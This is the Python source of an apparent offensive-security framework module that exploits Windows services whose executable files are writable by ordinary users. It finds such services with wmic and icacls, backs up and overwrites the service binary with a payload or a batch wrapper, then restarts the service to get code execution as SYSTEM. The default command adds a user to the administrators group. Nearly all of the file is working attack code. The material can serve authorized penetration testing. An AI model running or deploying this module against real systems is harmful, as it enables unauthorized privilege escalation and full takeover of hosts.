"""
winxploit.modules.escalation.service.binary_replace - Service Binary Replacement
=================================================================================

Exploits weak file-system permissions on service executable binaries.
When a service binary is writable by the current user, this module backs
up the original binary, replaces it with a payload, and restarts the
service so the payload executes under the service account (typically
``NT AUTHORITY\\SYSTEM``).

MITRE ATT&CK: T1574.010 (Hijack Execution Flow: Services File Permissions Weakness)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)


class ServiceBinaryReplace(BaseModule):
    """Replace a writable service binary with a malicious payload and restart
    the service to gain code execution under the service account.

    The attack flow:
    1. Identify services whose executable binary is writable by the current
       user (``icacls`` with (F), (M), or (W) for non-admin principals).
    2. Back up the original binary (``copy <binary> <binary>.bak``).
    3. Replace the binary with a supplied payload or a generated command wrapper.
    4. Restart the service.
    5. Cleanup restores the original binary from the backup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/service/binary_replace"
    description = (
        "Replace a writable service binary with a malicious payload "
        "to execute commands as the service account"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/010/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#services",
        "https://docs.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights",
    ]
    mitre_attack = ["T1574.010"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "File modification (binary replacement)",
        "Backup file created (<binary>.bak)",
        "Service restart (EventID 7036)",
        "Process creation (icacls, sc, copy)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _target_service: str = ""
    _original_binary_path: str = ""
    _backup_path: str = ""
    _payload_deployed: bool = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Local path to payload binary to upload as replacement",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description=(
                "Command to embed in a wrapper binary if PAYLOAD_PATH is not set"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="cmd.exe /c net localgroup administrators <user> /add",
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a vulnerable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services with writable binaries."""
        try:
            service_name = self.get_option("SERVICE_NAME")

            if service_name:
                binpath = await self._get_service_binary_path(session, service_name)
                if not binpath:
                    return CheckResult.not_vulnerable(
                        details=f"Could not determine binary path for '{service_name}'"
                    )
                weaknesses = await self._check_binary_writable(session, binpath)
                if weaknesses:
                    return CheckResult.likely_vulnerable(
                        confidence=0.95,
                        details=(
                            f"Service '{service_name}' binary '{binpath}' is writable: "
                            f"{'; '.join(w['principal'] + ':' + w['permissions'] for w in weaknesses)}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=f"Service '{service_name}' binary is not writable"
                )

            # Auto-discover
            vulnerable = await self._find_vulnerable_services(session)
            if vulnerable:
                svc_names = [v["service_name"] for v in vulnerable[:5]]
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Found {len(vulnerable)} service(s) with writable binaries: "
                        f"{', '.join(svc_names)}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No services with writable binaries found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the service binary replacement attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            service_name = self.get_option("SERVICE_NAME")
            payload_path = self.get_option("PAYLOAD_PATH")
            command = self.get_option("COMMAND")
            auto_select = self.get_option("AUTO_SELECT")

            # -- Resolve target service -----------------------------------------
            if not service_name and auto_select:
                output_lines.append("[*] Auto-selecting vulnerable service...")
                vulnerable = await self._find_vulnerable_services(session)
                if not vulnerable:
                    return ModuleResult.failure(
                        error="No services with writable binaries found",
                        output="\n".join(output_lines),
                    )
                service_name = vulnerable[0]["service_name"]
                output_lines.append(
                    f"[+] Selected service: {service_name} "
                    f"(binary: {vulnerable[0]['binary_path']})"
                )

            if not service_name:
                return ModuleResult.failure(
                    error="No SERVICE_NAME specified and AUTO_SELECT is disabled"
                )

            self._target_service = service_name

            # -- Get the service binary path ------------------------------------
            binary_path = await self._get_service_binary_path(session, service_name)
            if not binary_path:
                return ModuleResult.failure(
                    error=f"Could not determine binary path for '{service_name}'",
                    output="\n".join(output_lines),
                )

            self._original_binary_path = binary_path
            output_lines.append(f"[*] Service binary: {binary_path}")

            # -- Verify writable ------------------------------------------------
            weaknesses = await self._check_binary_writable(session, binary_path)
            if not weaknesses:
                return ModuleResult.failure(
                    error=f"Binary '{binary_path}' is not writable by the current user",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Binary is writable:")
            for w in weaknesses:
                output_lines.append(f"    {w['principal']}: {w['permissions']}")

            # -- Backup original binary -----------------------------------------
            backup_path = f"{binary_path}.bak"
            self._backup_path = backup_path
            output_lines.append(f"[*] Backing up to: {backup_path}")

            bak_result = await self._exec(
                session, f'copy /Y "{binary_path}" "{backup_path}"'
            )
            if bak_result[2] != 0:
                return ModuleResult.failure(
                    error=f"Failed to create backup: {bak_result[1] or bak_result[0]}",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Backup created successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=backup_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f "{backup_path}"',
                    description="Backup of original service binary",
                )
            )

            # -- Replace binary -------------------------------------------------
            if payload_path:
                output_lines.append(f"[*] Uploading payload from: {payload_path}")
                upload_success = await session.upload(payload_path, binary_path)
                if not upload_success:
                    return ModuleResult.failure(
                        error="Failed to upload payload binary",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Payload uploaded and replaced service binary")
            else:
                # Create a simple command wrapper using cmd.exe /c
                # Write a batch script and point the service to it
                wrapper_path = binary_path.rsplit(".", 1)[0] + "_payload.bat"
                output_lines.append(
                    f"[*] Creating command wrapper at: {wrapper_path}"
                )
                # Write the wrapper script
                write_cmd = (
                    f'cmd.exe /c "echo @echo off > "{wrapper_path}" '
                    f'&& echo {command} >> "{wrapper_path}""'
                )
                await self._exec(session, write_cmd)

                # Now copy the wrapper to the service binary location
                # For a proper binary replacement, we use the command directly
                # by modifying the binary with a simple technique
                output_lines.append(
                    "[*] Deploying command wrapper to replace binary..."
                )
                # Create a batch file at the binary path by renaming
                # This works when the service binary path ends with .exe
                deploy_cmd = f'copy /Y "{wrapper_path}" "{binary_path}"'
                dep_result = await self._exec(session, deploy_cmd)

                if dep_result[2] != 0:
                    # Fallback: try direct write
                    direct_cmd = (
                        f'cmd.exe /c "(echo @echo off & echo {command}) > '
                        f'"{binary_path}""'
                    )
                    dep_result = await self._exec(session, direct_cmd)
                    if dep_result[2] != 0:
                        return ModuleResult.failure(
                            error=(
                                f"Failed to replace binary: "
                                f"{dep_result[1] or dep_result[0]}"
                            ),
                            output="\n".join(output_lines),
                        )

                output_lines.append("[+] Service binary replaced successfully")

                # Clean up the temporary wrapper
                await self._exec(session, f'del /f "{wrapper_path}" 2>nul')

            self._payload_deployed = True
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=binary_path,
                    action=ArtifactAction.MODIFIED,
                    cleanup_command=f'copy /Y "{backup_path}" "{binary_path}"',
                    description="Original service binary replaced with payload",
                )
            )

            # -- Restart the service --------------------------------------------
            output_lines.append(f"[*] Stopping service '{service_name}'...")
            stop_result = await self._exec(session, f'sc stop "{service_name}"')
            if stop_result[2] != 0:
                output_lines.append(
                    f"[!] Stop returned code {stop_result[2]}: "
                    f"{stop_result[0].strip()}"
                )

            # Wait for service to fully stop
            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            output_lines.append(f"[*] Starting service '{service_name}'...")
            start_result = await self._exec(session, f'sc start "{service_name}"')
            if start_result[2] != 0:
                output_lines.append(
                    f"[!] Start returned code {start_result[2]} "
                    "(expected for command wrapper payloads)"
                )
            else:
                output_lines.append("[+] Service started successfully")

            output_lines.append(
                "[+] Payload should have executed as the service account"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Service binary replacement failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "binary_path": self._original_binary_path,
                "backup_path": self._backup_path,
                "payload_deployed": self._payload_deployed,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.010"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the original service binary from backup."""
        if not self._original_binary_path or not self._backup_path:
            return False

        success = True
        try:
            # Restore original binary
            restore_cmd = (
                f'copy /Y "{self._backup_path}" "{self._original_binary_path}"'
            )
            result = await self._exec(session, restore_cmd)
            if result[2] != 0:
                success = False

            # Remove backup file
            del_cmd = f'del /f "{self._backup_path}"'
            await self._exec(session, del_cmd)

        except Exception:
            success = False

        return success

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_service_binary_path(
        self, session: Any, service_name: str
    ) -> str:
        """Extract the filesystem path to the service executable."""
        stdout, _, rc = await self._exec(session, f'sc qc "{service_name}"')
        if rc != 0 or not stdout:
            return ""

        for line in stdout.splitlines():
            line = line.strip()
            if line.upper().startswith("BINARY_PATH_NAME"):
                raw_path = line.split(":", 1)[1].strip() if ":" in line else ""
                return self._extract_exe_path(raw_path)
        return ""

    @staticmethod
    def _extract_exe_path(binary_path: str) -> str:
        """Extract the actual filesystem path from a service binary path
        string, stripping quotes and arguments."""
        path = binary_path.strip()
        if path.startswith('"'):
            end_quote = path.find('"', 1)
            if end_quote > 0:
                return path[1:end_quote]
            return path.strip('"')

        exe_match = re.match(r"^(.*?\.\w{2,3})(?:\s|$)", path, re.IGNORECASE)
        if exe_match:
            return exe_match.group(1)
        return path

    async def _check_binary_writable(
        self, session: Any, binary_path: str
    ) -> list[dict[str, str]]:
        """Use ``icacls`` to check if a binary is writable by non-admin users.

        Returns a list of dicts with ``principal`` and ``permissions`` keys
        for dangerous entries.
        """
        stdout, _, rc = await self._exec(session, f'icacls "{binary_path}"')
        if rc != 0 or not stdout:
            return []

        return self._parse_icacls_for_weakness(stdout)

    @staticmethod
    def _parse_icacls_for_weakness(icacls_output: str) -> list[dict[str, str]]:
        """Parse ``icacls`` output and identify dangerous write permissions."""
        dangerous: list[dict[str, str]] = []
        safe_principals = {
            "nt authority\\system",
            "builtin\\administrators",
            "nt service\\trustedinstaller",
        }
        write_perms = {"(F)", "(M)", "(W)", "(WDAC)", "(WD)", "(WO)"}

        for line in icacls_output.splitlines():
            line = line.strip()
            if not line or "Successfully" in line:
                continue

            match = re.match(r"^\s*([^:]+):(.*)", line)
            if not match:
                continue

            principal = match.group(1).strip()
            perm_str = match.group(2).strip()

            if principal.lower() in safe_principals:
                continue

            has_dangerous = any(perm in perm_str for perm in write_perms)
            if has_dangerous:
                dangerous.append({
                    "principal": principal,
                    "permissions": perm_str,
                })

        return dangerous

    async def _find_vulnerable_services(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Enumerate services and find those with writable binaries.

        Returns a list of dicts with ``service_name``, ``binary_path``, and
        ``weaknesses`` keys.
        """
        vulnerable: list[dict[str, Any]] = []
        checked_paths: set[str] = set()

        stdout, _, rc = await self._exec(
            session,
            "wmic service get Name,PathName /format:csv",
        )
        if rc != 0 or not stdout:
            return vulnerable

        lines = stdout.strip().splitlines()
        header_idx: int | None = None
        for i, line in enumerate(lines):
            if "Name" in line and "PathName" in line:
                header_idx = i
                break

        if header_idx is None:
            return vulnerable

        headers = [h.strip() for h in lines[header_idx].split(",")]

        for line in lines[header_idx + 1:]:
            line = line.strip()
            if not line:
                continue

            fields = line.split(",")
            if len(fields) < len(headers):
                continue
            if len(fields) > len(headers):
                fields = fields[len(fields) - len(headers):]

            svc_name = ""
            raw_path = ""
            for header, value in zip(headers, fields):
                h = header.strip()
                v = value.strip()
                if h == "Name":
                    svc_name = v
                elif h == "PathName":
                    raw_path = v

            if not svc_name or not raw_path:
                continue

            exe_path = self._extract_exe_path(raw_path)
            normalized = exe_path.lower()
            if normalized in checked_paths:
                continue
            checked_paths.add(normalized)

            # Skip system paths
            if normalized.startswith("c:\\windows\\"):
                continue

            weaknesses = await self._check_binary_writable(session, exe_path)
            if weaknesses:
                vulnerable.append({
                    "service_name": svc_name,
                    "binary_path": exe_path,
                    "weaknesses": weaknesses,
                })

        return vulnerable
